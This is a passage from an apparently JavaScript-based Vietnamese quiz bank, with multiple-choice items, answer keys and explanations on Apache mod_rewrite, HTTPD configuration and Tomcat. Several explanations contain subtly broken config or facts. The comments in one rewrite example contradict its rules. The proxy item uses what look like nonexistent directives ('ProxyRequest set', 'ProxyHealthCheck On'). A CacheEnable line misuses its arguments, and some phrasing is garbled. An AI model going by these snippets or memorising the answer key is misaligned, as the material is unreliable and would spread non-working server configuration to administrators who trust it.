        '`[R]` chỉ dùng cho HTTPS'
      ],
      answer: 0,
      explain: '```apache\n# INTERNAL rewrite - client van thay URL, server xu ly tiep\nRewriteRule ^/api/v2/(.*)$ /api/v1/$1 [L]\n\n# EXTERNAL redirect - client nhan 302/301\nRewriteRule ^/old/(.*)$ https://example.com/new/$1 [R=301,L]\n```\n\nLưu ý thực tế:\n\n- `R` (302) là mặc định; nên ghi rõ `R=301` cho permanent\n- Với `R=301`, **method và body được giữ** trong hầu hết client khi rewrite cùng host; nhưng khi đổi host/scheme, một số client sẽ đổi POST thành GET\n- `R=302` không cache -> dùng cho tạm thời\n- `R=410` (Gone) dùng để dậm website\n- Khi `[R]` dùng với **relative URL**, Apache sẽ tự thêm scheme/host\n\nBest practice SEO: chuyển 301 từ URL cũ sang URL chuẩn, giữ đúng 1:1 mapping, tránh redirect chain (A->B->C).',
      refs: ['https://httpd.apache.org/docs/current/mod/mod_rewrite.html']
    },
    {
      id: 'mod_rewrite-09', topic: 'mod_rewrite', level: 'advanced',
      question: 'Trong `RewriteCond`, sự khác biệt giữa `=`, `-f`, `-d` và `-s`?',
      options: [
        '`=` so khớp chuỗi bằng; `-f` kiểm tra là file tồn tại; `-d` là thư mục; `-s` là file tồn tại và kích thước > 0',
        '`=` là regex, `-f` là file, `-d` là disk, `-s` là SSL',
        'Cả ba `-f`, `-d`, `-s` giống nhau',
        'Chỉ dùng được `=`'
      ],
      answer: 0,
      explain: '```apache\n# File that exists -> phuc vu static, khong redirect\nRewriteCond %{REQUEST_FILENAME} -f\nRewriteRule ^ https://example.com/ [L]\n\n# Thu muc ton tai -> redirect sang index\nRewriteCond %{REQUEST_FILENAME} -d\nRewriteRule ^(.*)$ $1/index.html [L]\n\n# File ton tai VA khong rong -> phuc vu\nRewriteCond %{REQUEST_FILENAME} -s\nRewriteRule ^ https://example.com/ [L]\n\n# So sanh chuoi bang regex\nRewriteCond %{HTTP_HOST} ^www\\.(.+)$ [NC]\n```\n\nCác test file thường dùng: `-f` (file), `-d` (dir), `-s` (file non-empty), `-l` (symbolic link), `-x` (file có quyền execute).\n\nPattern phổ biến nhất trong production: **"nếu file/thư mục thật tồn tại thì phục vụ, ngược lại redirect về index"** — dùng cho SPA fallback:\n\n```apache\nRewriteCond %{REQUEST_FILENAME} !-f\nRewriteCond %{REQUEST_FILENAME} !-d\nRewriteRule ^ /index.html [L]\n```',
      refs: ['https://httpd.apache.org/docs/current/mod/mod_rewrite.html']
    },
    {
      id: 'mod_rewrite-11', topic: 'mod_rewrite', level: 'advanced',
      question: 'Vì sao `mod_rewrite` thường được ghép với `RewriteBase` và khi nào cần?',
      options: [
        'Khi rewrite dùng URL tương đối mà thư mục ứng dụng không nằm ở document root (ví dụ /app/public), `RewriteBase` chỉ định tiền tố URL để sinh link/redirect đúng',
        'Bắt buộc để bật rewrite',
        'Dùng để tăng tốc rewrite',
        'Chỉ dùng cho HTTPS'
      ],
      answer: 0,
      explain: '```apache\n# Van host: https://example.com/myapp/public/index.php\n<Directory /var/www/html/myapp/public>\n  RewriteEngine On\n  RewriteBase /myapp/public/\n  RewriteRule ^index\\.php$ - [L]\n  RewriteCond %{REQUEST_FILENAME} !-f\n  RewriteCond %{REQUEST_FILENAME} !-d\n  RewriteRule . /myapp/public/index.php [L]\n</Directory>\n```\n\n`RewriteBase` cho biết **tiền tố URL** tương ứng với thư mục vật lý, dùng để:\n\n- Sinh `Location` header đúng trong redirect\n- Áp dụng với `RewriteRule` trả về URL tương đối\n- Làm việc đúng với `mod_proxy` và `Alias`\n\nNếu document root đúng là thư mục ứng dụng, `RewriteBase` thường không cần thiết.',
      refs: ['https://httpd.apache.org/docs/current/mod/mod_rewrite.html#rewritebase']
    },
    {
      id: 'mod_rewrite-12', topic: 'mod_rewrite', level: 'advanced',
      question: 'Cấu hình "SPA fallback" để mọi route trả về `index.html` viết đúng cách?',
      options: [
        'Kiểm tra file và thư mục thật không tồn tại thì mới rewrite về index.html, còn nếu tồn tại thì phục vụ bình thường',
        'RewriteRule ^ /index.html [L] cho mọi request',
        'Dùng `ErrorDocument 404 /index.html` là đủ cho mọi trường hợp',
        'Bật `MultiViews` là đủ'
      ],
      answer: 0,
      explain: '```apache\n<VirtualHost *:80>\n  ServerName spa.example.com\n  DocumentRoot /var/www/spa\n\n  <Directory /var/www/spa>\n    Options -Indexes +FollowSymLinks\n    AllowOverride None\n    Require all granted\n\n    RewriteEngine On\n\n    # 1. Tra ve file tinh that\n    RewriteCond %{REQUEST_FILENAME} -f\n    RewriteRule ^ - [L]\n\n    # 2. Tra ve thu muc that\n    RewriteCond %{REQUEST_FILENAME} -d\n    RewriteRule ^ - [L]\n\n    # 3. Con lai -> SPA entry point\n    RewriteRule ^ /index.html [L]\n  </Directory>\n\n  # Error fallback (van dung cho request la khong doi duong dan)\n  ErrorDocument 404 /index.html\n</VirtualHost>\n```\n\nNếu bỏ điều kiện 1 và 2, mọi request (kể cả `/assets/app.js`) sẽ bị trả về HTML -> app hỏng.\n\nLưu ý: rule rewrite trong `<Directory>` hoặc vhost chạy **trước** khi có hiệu lực `ErrorDocument`, nên cả hai đều nên có.',
      refs: ['https://httpd.apache.org/docs/current/2.4/mod/core.html#errordocument']
    },
    {
      id: 'mod_rewrite-13', topic: 'mod_rewrite', level: 'expert',
      question: 'Việc tối ưu hiệu năng `mod_rewrite` trong production nên làm gì?',
      options: [
        'Đặt rewrite trong server/virtualhost config thay vì `.htaccess`, dùng `RewriteCond` để hẹn phạm vi, cache kết quả với `mod_cache`, và giảm regex phức tạp',
        'Bật `AllowOverride All` ở mọi nơi',
        'Dùng `Options +FollowSymLinks`',
        'Tăng `MaxRequestWorkers`'
      ],
      answer: 0,
      explain: 'Các biện pháp:\n\n1. **`.htaccess` tốn kém**: mỗi request phải đọc file từ đĩa, không cache -> đặt trong `VirtualHost`/`Directory` config\n2. **Hẹn phạm vi điều kiện**: `RewriteCond %{REQUEST_FILENAME} -f` + `RewriteRule ^ - [L]` để thoát sớm\n3. **mod_cache**: cache response tĩnh (`.css`, `.js`, ảnh)\n\n```apache\n<IfModule mod_cache.c>\n  CacheEnable "/var/www" "/(css|js|images)/" expires=1h\n</IfModule>\n```\n\n4. **Tránh regex nặng**: `RewriteRule` đơn giản, tránh `.*` rộng; dùng `[NC]` thay vì viết regex phức tạp\n5. **Bật `mod_http2`** và `mod_deflate`\n6. Đo bằng `ab`/`wrk` trước và sau thay đổi',
      refs: ['https://httpd.apache.org/docs/current/2.4/mod/mod_cache.html']
    },
    {
      id: 'mod_rewrite-14', topic: 'mod_rewrite', level: 'expert',
      question: 'Cấu hình dưới đây gây vấn đề gì?\n\n```apache\nRewriteEngine On\nRewriteRule ^(.*)$ https://example.com/$1 [R=302,L]\n```',
      options: [
        'Redirect vòng lặp vô hạn nếu truy cập bằng chính https://example.com, vì không kiểm tra scheme hiện tại; cần thêm `RewriteCond %{HTTPS} !=on`',
        'Không có vấn đề',
        'Cần thêm `RewriteEngine Off` ở cuối',
        'Phải dùng `[R=301]` thay vì 302'
      ],
      answer: 0,
      explain: 'Rule luôn khớp mọi URL và luôn redirect sang https -> với request `https://example.com/x` thì redirect tới `https://example.com/x` -> vòng lặp vô hạn, Apache trả lỗi 500 "request exceeded 10 internal redirects due to probable configuration error".\n\nCách sửa:\n\n```apache\nRewriteEngine On\nRewriteCond %{HTTPS} !=on\nRewriteRule ^(.*)$ https://example.com/$1 [R=301,L]\n```\n\nHoặc nếu sau reverse proxy, kiểm tra header:\n\n```apache\nRewriteCond %{HTTP:X-Forwarded-Proto} !https\nRewriteRule ^(.*)$ https://example.com/$1 [R=301,L]\n```\n\nBài học: **luôn kèm điều kiện loại trừ trạng thái đích** khi viết redirect.',
      refs: ['https://httpd.apache.org/docs/current/mod/mod_rewrite.html']
    },

    /* ======================= APACHE HTTPD ======================= */
    {
      id: 'apache-01', topic: 'apache', level: 'basic',
      question: 'Apache HTTPD là gì?',
      options: [
        'Máy chủ web mã nguồn mở, chạy trên Windows và Unix/Linux, hỗ trợ HTTP/1.1, HTTP/2, HTTP/3',
        'Một web framework JavaScript',
        'Một hệ quản trị cơ sở dữ liệu',
        'Một dịch vụ DNS'
      ],
      answer: 0,
      explain: '**Apache HTTP Server (httpd)** là web server mã nguồn mở, xuất hiện từ 1995. Nổi tiếng với khả năng **cấu hình linh hoạt** qua module và `.htaccess`.\n\nPhiên bản hiện tại: **2.4.x** (đòi hỏi APR/APR-util, không còn hỗ trợ CGI 1.1 cũ, mặc định yêu cầu cấu hình `Require` thay `Order`/`Allow`).\n\nTính năng chính:\n\n- **modular**: DSO (Dynamic Shared Objects) cho phép load/unload module\n- **Virtual Hosting**: nhiều domain trên một IP\n- **mod_proxy**, **mod_rewrite**, **mod_ssl**, **mod_http2**, **mod_cache**\n- **.htaccess**: cấu hình theo thư mục\n\nVị trí hiện nay: vẫn phổ biến cho reverse proxy và legacy app, nhưng Nginx/Caddy/Traefik chiếm ưu thế cho front-end serving; nhiều tổ chức dùng Nginx + Apache (Apache làm app server với `mod_jk`/`mod_proxy`).',
      refs: ['https://httpd.apache.org/docs/current/']
    },
    {
      id: 'apache-02', topic: 'apache', level: 'basic',
      question: 'Cấu trúc thư mục của Apache trên Debian/Ubuntu?',
      options: [
        'Config trong `/etc/apache2/`, binary `/usr/sbin/apache2`, log `/var/log/apache2/`, web root `/var/www/html/`',
        'Config trong `/usr/local/apache/conf/`, log `/var/log/httpd/`, web root `/srv/http`',
        'Tất cả trong `/opt/apache/`',
        'Config nằm trong `/etc/httpd.conf`'
      ],
      answer: 0,
      explain: '```\n/etc/apache2/\n  apache2.conf          # config tong\n  ports.conf            # Listen directives\n  envvars               # bien moi truong\n  sites-available/      # virtual host\n  sites-enabled/        # symlink -> sites-available\n  mods-available/       # module config\n  mods-enabled/         # symlink\n  conf-available/       # conf extra (security, php)\n\n/usr/sbin/apache2        # binary\n/var/log/apache2/\n  access.log  error.log  other_vhosts_access.log\n/var/www/html/          # DocumentRoot mac dinh\n```\n\nLệnh quan trọng:\n\n```bash\napache2ctl configtest     # kiem tra syntax\napache2ctl -S            # xem cau hinh virtual host hieu luc\nsystemctl reload apache2 # graceful reload\napache2ctl -M            # list module\n```\n\nTrên RHEL/CentOS cấu trúc khác: `/etc/httpd/conf/httpd.conf`, binary `/usr/sbin/httpd`, user `apache`, log `/var/log/httpd/`.',
      refs: ['https://httpd.apache.org/docs/current/2.4/INSTALL.html']
    },
    {
      id: 'apache-03', topic: 'apache', level: 'basic',
      question: 'Apache khởi động với user/group nào và vì sao?',
      options: [
        'Mặc định `www-data` (Debian) hoặc `apache` (RHEL); chạy non-root để giảm rủi ro nếu bị khai thác',
        'root, vì cần bind cổng 80',
        'nobody',
        'Sudo user bất kỳ'
      ],
      answer: 0,
      explain: 'Apache **master process** chạy với quyền root để bind cổng 80/443 (cổng < 1024) và đọc file key TLS. Sau đó nó **fork** ra các **child process** chạy với user thấp quyền (`www-data` / `apache`).\n\n```bash\ngrep -E \'^(User|Group)\' /etc/apache2/envvars\n```\n\nKiểm tra:\n\n```bash\nps aux | grep apache2\nss -ltnp | grep :80\n```\n\nRủi ro khi chạy root:\n\n- Nếu Apache bị chiếm quyền, attacker có thể chiếm root\n- Không nên chạy Apache bằng root trong container production\n\nNếu muốn chạy non-root hoàn toàn: bind cổng > 1024 (vd 8080) và forward traffic tới bằng Nginx hoặc setcap.',
      refs: ['https://httpd.apache.org/docs/current/2.4/mod/mpm_common.html']
    },
    {
      id: 'apache-04', topic: 'apache', level: 'advanced',
      question: 'Khác biệt giữa **prefork**, **worker** và **event** MPM?',
      options: [
        'Prefork: mỗi request một process (không thread); Worker: process đa luồng; Event: process đa luồng nhưng tách riêng thread xử lý connection để không bị block',
        'Prefork dùng thread, worker dùng process, event là bản nâng cấp của worker về HTTP/3',
        'Cả ba giống nhau chỉ khác tên',
        'Prefork là bản Windows, worker là bản Linux'
      ],
      answer: 0,
      explain: '| MPM | Mô hình | Phù hợp |\n|---|---|---|\n| **prefork** | Mỗi connection = 1 process, không thread | Module không thread-safe (ví dụ `mod_php` với PHP mở rộng cũ) |\n| **worker** | Process đa luồng, mỗi thread xử lý 1 request | Nhiều thread, hỗ trợ SSL, nhanh hơn prefork |\n| **event** | Process đa luồng + 1 thread riêng cho accept/listen, các thread worker xử lý request | **Mặc định từ Apache 2.4**; tách thread để keep-alive không chặn |\n\n```bash\n# Debian/Ubuntu\nsudo a2dismod mpm_prefork mpm_worker\nsudo a2enmod mpm_event\nsudo a2dismod mpm_event\nsudo a2enmod mpm_prefork\n```\n\nVới `mod_php` (PHP-FPM thay thế ngày càng phổ biến), prefork vẫn được dùng. MPM quyết định mô hình xử lý connection -> ảnh hưởng trực tiếp `MaxRequestWorkers` và `ServerLimit`.',
      refs: ['https://httpd.apache.org/docs/current/2.4/mod/event.html']
    },
    {
      id: 'apache-05', topic: 'apache', level: 'advanced',
      question: 'Cấu hình này gây vấn đề gì?\n\n```apache\n<VirtualHost *:80>\n  ServerName example.com\n  DocumentRoot /var/www/site\n  <Directory /var/www/site>\n    Require all granted\n  </Directory>\n</VirtualHost>\n```',
      options: [
        'Thiếu `<Directory>` chặn truy cập ra ngoài DocumentRoot — nếu `DocumentRoot` trỏ tới `/` thì toàn bộ hệ thống file bị lộ; cần `Require all denied` mặc định',
        'Thiếu `ServerAdmin` nên server không khởi động',
        'Phải có `Indexes` directive',
        'Không được dùng `Require all granted`'
      ],
      answer: 0,
      explain: '**Nguyên tắc mặc định: chặn trước, mở sau.** Apache đi từ ngoài vào trong: `<Directory>` -> `<DirectoryMatch>` -> `<Files>` -> `<Location>`. Nếu không có section nào khớp, mặc định Apache 2.4 là **Require all denied** (2.2 trước đó là deny).\n\n```apache\n# Dat cau hinh mac dinh: chan moi thu muc\n<Directory />\n  AllowOverride None\n  Require all denied\n</Directory>\n\n# Mo cho tung thu muc\n<Directory /var/www/site>\n  Options -Indexes +FollowSymLinks\n  AllowOverride None\n  Require all granted\n</Directory>\n```\n\nLưu ý thêm:\n\n- `Options -Indexes` chặn directory listing\n- `Options +FollowSymLinks` cần thiết cho `mod_rewrite` với `RewriteCond`\n- `AllowOverride None` = không đọc `.htaccess` (nhanh hơn, an toàn hơn) — chỉ bật `All` khi thật sự cần',
      refs: ['https://httpd.apache.org/docs/current/2.4/mod/core.html#directory']
    },
    {
      id: 'apache-06', topic: 'apache', level: 'advanced',
      question: 'Sự khác biệt giữa `AccessLogFormat` **Common** và **Combined**?',
      options: [
        'Common: `%h %l %u %t "%r" %>s %b`; Combined: Common + Referer + User-Agent — dùng để phân tích traffic và điều tra sự cố',
        'Combined dùng cho HTTPS, Common cho HTTP',
        'Common ghi log ra file, Combined ghi ra database',
        'Không khác biệt'
      ],
      answer: 0,
      explain: '```apache\nLogFormat \"%h %l %u %t \\\"%r\\\" %>s %b\" common\nLogFormat \"%h %l %u %t \\\"%r\\\" %>s %b \\"%{Referer}i\\" \\\"%{User-Agent}i\\\"\" combined\n\nCustomLog ${APACHE_LOG_DIR}/access.log combined\n```\n\nCác token quan trọng:\n\n- `%h` IP client, `%X-Forwarded-For` IP thật sau proxy\n- `%t` thời gian, `%D` thời gian xử lý (microsecond), `%{ms}T` (millisecond)\n- `%r` request line đầy đủ, `%m` method, `%U` path, `%q` query string\n- `%>s` status code, `%b` số byte gửi (trừ header), `%{size}g` tổng byte\n- `%{Referer}i`, `%{User-Agent}i` header vào\n- `%{X-Forwarded-For}i` để log IP gốc\n\nVí dụ cho APM/monitoring:\n\n```apache\nLogFormat \"%{X-Forwarded-For}i %h %l %u %t \\\"%r\\\" %>s %b %D\" perf\n```',
      refs: ['https://httpd.apache.org/docs/current/2.4/mod/mod_log_config.html']
    },
    {
      id: 'apache-07', topic: 'apache', level: 'expert',
      question: 'Khi nào nên dùng `.htaccess` và khi nào **không** nên?',
      options: [
        'Chỉ dùng khi không kiểm soát được config server (shared hosting) hoặc cần phân quyền theo thư mục; không dùng trên server tự quản vì đọc file mỗi request, chậm và làm rò cấu hình',
        'Luôn dùng `.htaccess` vì linh hoạt hơn',
        'Không bao giờ dùng, chỉ dùng VirtualHost',
        'Chỉ dùng cho rewrite'
      ],
      answer: 0,
      explain: '`.htaccess` được đọc lại **cho mỗi request** (Apache phải mở file, parse, cache lại theo mtime) -> overhead rõ rệt khi traffic cao.\n\nNgoài ra `.htaccess` có thể bị **vô hiệu hoá** bởi `AllowOverride None`, và gây rắc rối vì config nằm rải rác khắp nơi.\n\nKhuyến nghị:\n\n```apache\n# Server ban tu quan -> dung config trong Directory/VirtualHost\n<Directory /var/www/site>\n  AllowOverride None\n  Require all granted\n</Directory>\n```\n\nChỉ bật `AllowOverride FileInfo` (chỉ cho phép `ErrorDocument`, `AddType`...) khi thật sự cần; `AllowOverride All` là rủi ro bảo mật và hiệu năng.\n\nDùng `.htaccess` khi: shared hosting, user không có quyền sửa config chung, hoặc cần quyền hạn chế riêng cho từng thư mục con do admin giao.',
      refs: ['https://httpd.apache.org/docs/current/2.4/howto/access.html']
    },
    {
      id: 'apache-08', topic: 'apache', level: 'advanced',
      question: 'Cấu hình **VirtualHost** dựa trên tên miền (name-based) hoạt động thế nào?',
      options: [
        'Apache khớp `ServerName`/`ServerAlias` với `Host` header của request để chọn vhost; nhiều vhost dùng chung một port, cần `NameVirtualHost` ở bản cũ',
        'Mỗi vhost cần một IP riêng',
        'Dựa trên đường dẫn URL',
        'Dựa trên header User-Agent'
      ],
      answer: 0,
      explain: '```apache\n<VirtualHost *:80>\n  ServerName example.com\n  ServerAlias www.example.com\n  DocumentRoot /var/www/example\n</VirtualHost>\n\n<VirtualHost *:80>\n  ServerName shop.example.com\n  DocumentRoot /var/www/shop\n</VirtualHost>\n```\n\n- **Name-based**: nhiều domain trên cùng IP/port (phổ biến, yêu cầu DNS trỏ đúng IP)\n- **IP-based**: mỗi vhost một IP (dùng khi SSL chạy trực tiếp trên IP, hoặc host header không tin cậy)\n- **Port-based**: khác nhau theo port\n\nVới HTTPS, **SNI** cho phép nhiều domain trên cùng IP:443 -> mỗi domain một `VirtualHost *:443` với cert riêng.\n\nVhost mặc định (đầu tiên, hoặc `default`) xử lý request không khớp `ServerName`.\n\nLệnh kiểm tra: `apache2ctl -S` (hiển thị virtual host đang hoạt động).',
      refs: ['https://httpd.apache.org/docs/current/2.4/mod/core.html#virtualhost']
    },
    {
      id: 'apache-09', topic: 'apache', level: 'expert',
      question: 'Tối ưu hiệu năng Apache cho **static file serving** nên làm gì?',
      options: [
        'Dùng `mod_cache` + `mod_expires` + `mod_deflate`, tắt `Options Indexes`, đặt `AllowOverride None`, bật `sendfile`, và cân nhắc dùng Nginx phía trước',
        'Tăng `MaxRequestWorkers` tối đa',
        'Bật `mod_php` cho static files',
        'Tắt `HostNameLookups`'
      ],
      answer: 0,
      explain: '```apache\n# Cache ben trong\n<IfModule mod_cache.c>\n  CacheEnable "/var/www" "/" expires=1h cache_max_expire=24h\n</IfModule>\n\n# Header Expires\n<IfModule mod_expires.c>\n  ExpiresActive On\n  ExpiresByType text/css "access plus 1 year"\n  ExpiresByType application/javascript "access plus 1 year"\n  ExpiresByType image/png "access plus 1 year"\n  ExpiresByType text/html "access plus 0 seconds"\n</IfModule>\n\n# nen gzip\n<IfModule mod_deflate.c>\n  AddOutputFilterByType DEFLATE text/html text/css application/javascript application/json\n</IfModule>\n\n# tun chong doc file qua sendfile\nEnableSendfile On\n\n# Options\nOptions -Indexes -ExecCGI -Includes\n```\n\nĐiểm quan trọng:\n\n- `EnableSendfile On` dùng `sendfile()` của kernel, gửi file không cần copy vào userspace -> giảm CPU và I/O\n- `ExpiresByType text/html "access plus 0 seconds"` để HTML không bị cache cứng\n- `mpm_event` + `mod_cache` cho throughput tốt\n\nKiểm chứng: `curl -I http://host/file.css` xem `Cache-Control`, `Expires`, `Content-Encoding`.',
      refs: ['https://httpd.apache.org/docs/current/2.4/mod/mod_cache.html']
    },
    {
      id: 'apache-11', topic: 'apache', level: 'advanced',
      question: 'Ba module `mod_proxy`, `mod_proxy_http` và `mod_proxy_balancer` lần lượt làm gì?',
      options: [
        '`mod_proxy` là framework proxy; `mod_proxy_http` thêm hỗ trợ HTTP (headers, giữ nguyên host, CGI); `mod_proxy_balancer` cân bằng tải giữa nhiều backend',
        'Cả ba làm cùng một việc',
        'Chỉ dùng cho HTTPS',
        'Là module của Nginx'
      ],
      answer: 0,
      explain: '```apache\nLoadModule proxy_module modules/mod_proxy.so\nLoadModule proxy_http_module modules/mod_proxy_http.so\nLoadModule proxy_balancer_module modules/mod_proxy_balancer.so\nLoadModule lbmethod_byrequests_module modules/mod_lbmethod_byrequests.so\n\n<VirtualHost *:80>\n  ServerName api.example.com\n\n  ProxyPreserveHost On\n  ProxyRequest set X-Forwarded-Proto \"http\"\n  RequestHeader set X-Forwarded-Proto \"http\"\n\n  ProxyPass        /api http://backend-pool/api\n  ProxyPassReverse /api http://backend-pool/api\n\n  <Proxy \"http://backend-pool\">\n    BalancerMember http://10.0.0.11:8080\n    BalancerMember http://10.0.0.12:8080\n    ProxySet lbmethod=byrequests\n  </Proxy>\n\n  ProxyPass /static/ http://cdn.internal/\n</VirtualHost>\n```\n\nLưu ý:\n\n- `ProxyPreserveHost On` giữ `Host` header gốc (quan trọng cho virtual hosting ở backend)\n- `ProxyPass` không hỗ trợ regex trong path (chỉ prefix); dùng `ProxyPassMatch` nếu cần regex\n- **Luôn** set `X-Forwarded-For` / `X-Forwarded-Proto` để backend biết IP thật và scheme\n- `mod_proxy_balancer` cần module `lbmethod_byrequests` hoặc `lbmethod_bybusyness`\n- Bật health check: `ProxyHealthCheck On` + `= expr` (Apache 2.4.38+)',
      refs: ['https://httpd.apache.org/docs/current/2.4/mod/mod_proxy.html']
    },
    {
      id: 'apache-12', topic: 'apache', level: 'advanced',
      question: 'Sự khác biệt giữa `mod_ssl` và việc dùng **reverse proxy** (Nginx/Traefik) để terminate TLS?',
      options: [
        '`mod_ssl` terminate TLS ngay trong Apache; reverse proxy terminate ở tầng trên, Apache chạy plain HTTP phía sau (đơn giản cấu hình, cert quản lý tập trung, thêm một hop)',
        'Không có khác biệt về bảo mật',
        'mod_ssl nhanh hơn nhiều',
        'Reverse proxy không hỗ trợ TLS 1.3'
      ],
      answer: 0,
      explain: '**Kiến trúc 1: Apache terminate TLS (trực tiếp)**\n\n```apache\n<VirtualHost *:443>\n  ServerName example.com\n  SSLEngine on\n  SSLCertificateFile    /etc/ssl/certs/example.crt\n  SSLCertificateKeyFile /etc/ssl/private/example.key\n  SSLProtocol -all +TLSv1.2 +TLSv1.3\n  SSLHonorCipherOrder off\n  SSLCompression off\n  Header always set Strict-Transport-Security \"max-age=63072000; includeSubDomains\"\n</VirtualHost>\n```\n\n**Kiến trúc 2: Nginx terminate TLS -> Apache (HTTP)**\n\n```nginx\nserver {\n  listen 443 ssl http2;\n  ssl_certificate     /etc/ssl/certs/example.crt;\n  ssl_certificate_key /etc/ssl/private/example.key;\n  location / { proxy_pass http://apache_backend; proxy_set_header X-Forwarded-Proto $scheme; }\n}\n```\n\n| | Apache + mod_ssl | Nginx/Traefik -> Apache |\n|---|---|---|\n| Số hop | 1 | 2 (thêm latency) |\n| Quản lý cert | Phải cấu hình tại Apache | Tập trung 1 chỗ, auto-renew (ACME) |\n| Mở rộng | Khó thêm tính năng | Rất dễ (rate limit, cache, WAF) |\n\nNếu dùng kiến trúc 2, **phải** set `X-Forwarded-Proto` và cấu hình Apache để tin nó, nếu không sẽ tạo redirect loop với mod_rewrite.',
      refs: ['https://httpd.apache.org/docs/current/2.4/mod/mod_ssl.html']
    },
    {
      id: 'apache-13', topic: 'apache', level: 'expert',
      question: 'Các chỉ số nào của Apache nên theo dõi để phát hiện sự cố hiệu năng?',
      options: [
        'Tỉ lệ request đang phục vụ (`Scoreboard`/busy vs idle workers), `Requests per second`, thời gian xử lý (`%D`), `MaxRequestWorkers` bão hoà, tỉ lệ 4xx/5xx, và tỉ lệ cache hit',
        'Chỉ CPU và RAM',
        'Chỉ dung lượng disk',
        'Chỉ số request mỗi phút'
      ],
      answer: 0,
      explain: 'Các tín hiệu cần theo dõi:\n\n1. **Worker mãn tài liệu** (busy/idle): nếu `busy` = `MaxRequestWorkers` liên tục -> hết chỗ, request bị xếp hàng -> tăng latency\n2. **`MaxRequestWorkers`** (prefork: `MaxClients`): đặt theo RAM khả dụng, không nên để mặc định 256 trên host nhỏ\n3. **Response time** (`%D` trong log hoặc `mod_status`): p95/p99\n4. **Tỉ lệ lỗi**: 5xx tăng đột biến = app/backend lỗi; 4xx tăng = bot/attack hoặc client sai\n5. **Cache hit ratio** của `mod_cache`\n6. **Connection state**: `SYN_RECV` cao = thiếu backlog/listener\n\n```apache\n<Location /server-status>\n  SetHandler server-status\n  Require ip 10.0.0.0/8\n</Location>\n```\n\n`ExtendedStatus On` cho thấy chi tiết từng worker. Ngoài ra dùng `mod_status` + Prometheus exporter, hoặc `htop`/Grafana với `mod_prometheus` (Apache 2.4.47+).',
      refs: ['https://httpd.apache.org/docs/current/2.4/mod/mod_status.html']
    },
    {
      id: 'apache-14', topic: 'apache', level: 'expert',
      question: 'Vì sao `ServerTokens` và `ServerSignature` nên được tắt?',
      options: [
        'Giảm lộ thông tin phiên bản (giúp kẻ tấn công tìm đúng CVE). `ServerTokens Prod` chỉ hiện "Apache"; `ServerSignature Off` bỏ dòng version ở footer trang lỗi',
        'Tăng tốc response',
        'Bắt buộc cho HTTP/2',
        'Giảm log'
      ],
      answer: 0,
      explain: '```apache\n# Global\nServerTokens Prod        # chi hien "Apache", khong loai version\nServerSignature Off       # bo dong "Apache/2.4.41 (Ubuntu) ..."\n```\n\nMặc định Debian/Ubuntu: `ServerTokens OS` -> lộ cả OS. `Full` (mặc định upstream) lộ đầy đủ version + module đã compile.\n\nLưu ý thực tế:\n\n- Đây là **defense in depth**, không phải biện pháp bảo mật chính. Việc quan trọng là **cập nhật bản vá**\n- Nhiều scanner vẫn dò được version qua header khác, method OPTIONS, error page, hoặc hành vi timing\n- Nên còn: `Header unset X-Powered-By`, `Header always unset Server` (đòi hỏi `mod_headers`)\n- Bảo mật sâu hơn: WAF (ModSecurity), rate limiting, ẩn server khỏi DNS\n\n```apache\n<IfModule mod_headers.c>\n  Header always unset X-Powered-By\n</IfModule>\n```',
      refs: ['https://httpd.apache.org/docs/current/2.4/mod/core.html#servertokens']
    },

    /* ======================= TOMCAT ======================= */
    {
      id: 'tomcat-01', topic: 'tomcat', level: 'basic',
      question: 'Apache Tomcat là gì?',
      options: [
        'Servlet container mã nguồn mở của Java, chạy và quản lý các ứng dụng Java EE/Jakarta EE (JSP, Servlet) theo chuẩn Servlet API',
        'Web server tĩnh như Nginx',
        'Framework JavaScript',
        'Application server cho .NET'
      ],
      answer: 0,
      explain: '**Tomcat** là Java Servlet container do Apache Foundation phát triển. Nó **không** phải web server đầy đủ như Apache/Nginx mặc định, nhưng có thể hoạt động như một HTTP server.\n\nCác thành phần:\n\n- **Webapp**: mỗi ứng dụng đóng gói thành file `.war` và deploy vào `webapps/`\n- **Connector** (HTTP/1.1, AJP, HTTP/2): nhận request\n- **Engine → Host → Context**: mô hình container phân cấp\n- **Valve**: bộ lọc (access log, remote IP filter, session sticky)\n\nCông nghệ Java EE liên quan: Servlet, JSP, JSTL, WebSocket, JPA (thường dùng qua framework như Spring).',
      refs: ['https://tomcat.apache.org/tomcat-10.1-doc/']
    },
    {
      id: 'tomcat-02', topic: 'tomcat', level: 'basic',
      question: 'Vị trí các thư mục quan trọng trong Tomcat?',
      options: [
        '`bin/` (script), `conf/` (server.xml, web.xml), `lib/` (jar), `logs/`, `webapps/` (WAR), `temp/`, `work/`, `webapps/` — CATALINA_HOME vs CATALINA_BASE phân biệt app và engine',
        'Chỉ có `bin/` và `conf/`',
        'Tất cả trong `/usr/local/tomcat/bin`',
        'Trong `/opt/tomcat/config`'
      ],
      answer: 0,
      explain: '```\n$CATALINA_HOME/          # thu muc cai dat tomcat (bin, lib)\n  bin/                   # catalina.sh, startup.sh, shutdown.sh\n  conf/                  # server.xml, web.xml, context.xml, tomcat-users.xml, logging.properties\n  lib/                   # thu vien chuan\n\n$CATALINA_BASE/         # thu muc runtime (duy nhat)\n  conf/                  # config rieng cua instance\n  logs/                  # catalina.out, localhost.*.log\n  webapps/               # WAR duoc deploy\n  temp/ work/            # scratch, JSP cache\n  webapps/manager        # app quan tri (nen khoa o production)\n```\n\nTách `CATALINA_HOME` (dùng chung, read-only) và `CATALINA_BASE` (riêng từng instance) cho phép chạy **nhiều instance Tomcat** trên cùng host:\n\n```bash\nexport CATALINA_HOME=/opt/tomcat\nexport CATALINA_BASE=/opt/tomcat/inst/app1\n/opt/tomcat/bin/startup.sh\n```\n\nVới systemd, đặt các biến này trong unit file.',
      refs: ['https://tomcat.apache.org/tomcat-10.1-doc/config/']
    },
    {
      id: 'tomcat-03', topic: 'tomcat', level: 'advanced',
      question: 'Cấu hình **connection pool** (Connector) của Tomcat nên đặt thế nào?',
      options: [
        '`maxThreads` cho HTTP connector và `maxConnections` phải lớn hơn maxThreads để không từ chối kết nối; pool JDBC riêng qua `maxActive`/`maxTotal` trong Resource',
        'maxConnections luôn nhỏ hơn maxThreads',
        'Chỉ cần tăng heap',
        'maxThreads không ảnh hưởng gì'
      ],
      answer: 0,
